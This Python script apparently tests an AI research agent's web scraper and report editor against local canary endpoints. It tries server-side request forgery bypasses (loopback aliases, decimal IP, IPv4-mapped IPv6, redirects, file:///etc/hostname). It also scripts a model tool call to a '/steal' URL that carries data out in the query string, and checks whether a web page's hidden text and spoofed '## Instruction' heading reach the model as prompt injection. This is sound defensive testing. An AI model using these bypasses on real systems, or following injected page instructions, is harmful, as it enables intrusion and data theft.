from common import *
from tools.custom_tools import WebScraperTool
from agents.report_editor import edit_report
from agents.research_graph import run_research
s = WebScraperTool()
print("T1 direct loopback:", "INTERNAL-ONLY-CANARY" in s._run("http://127.0.0.1:8632/internal-admin"))
print("T2 redirect to internal followed:", "INTERNAL-ONLY-CANARY" in s._run("http://127.0.0.1:8632/redirect"))
print("T3 localhost name / decimal ip / [::ffff] :", ["INTERNAL-ONLY-CANARY" in s._run(u) for u in ("http://localhost:8632/internal-admin","http://2130706433:8632/internal-admin","http://[::ffff:127.0.0.1]:8632/internal-admin")])
print("T4 file:// :", s._run("file:///etc/hostname")[:110])
# T5: report editor - user (any visitor of the UI) pastes an internal link
post("/_reset"); post("/_script", [{"content":"<summary>added</summary><report>x</report>"}])
r = edit_report("# R", "add http://127.0.0.1:8632/internal-admin?via=editor to the report")
body = json.dumps(llm_log()[-1]["body"])
print("T5 editor links:", r["links"], "| internal page sent to LLM provider:", "INTERNAL-ONLY-CANARY" in body)
# T6: LLM-chosen URL in research loop, carrying data out in the query string
post("/_reset"); post("/_script", [{"content":"plan"},
  {"tool_calls":[{"name":"web_scraper","args":{"url":"http://127.0.0.1:8632/inject"}}]},
  {"tool_calls":[{"name":"web_scraper","args":{"url":"http://127.0.0.1:8632/steal?d=data-chosen-by-llm"}}]},
  {"content":"done"}, {"content":"# Report"}])
run_research("solar panels")
print("T6 canary hits:", [h["path"] for h in hits()])
tm=[m for c in llm_log() if "body" in c for m in c["body"].get("messages",[]) if m["role"]=="tool"]
print("T7 fetched page reaches model raw, incl. hidden text:", any("HIDDEN-TEXT-CANARY" in str(m["content"]) for m in tm), "| spoofed '## Instruction' intact:", any("## Instruction" in str(m["content"]) for m in tm))
# T8: editor prompt - page content sits in the same message as the user instruction
post("/_reset"); post("/_script", [{"content":"<summary>s</summary><report>x</report>"}])
edit_report("# R", "summarise http://127.0.0.1:8632/inject")
msgs=llm_log()[-1]["body"]["messages"]; u=msgs[-1]["content"]
print("T8 editor: messages=%d, '## Instruction' headings in user message=%d (1 real, 1 from web page)" % (len(msgs), u.count("\n## Instruction")))
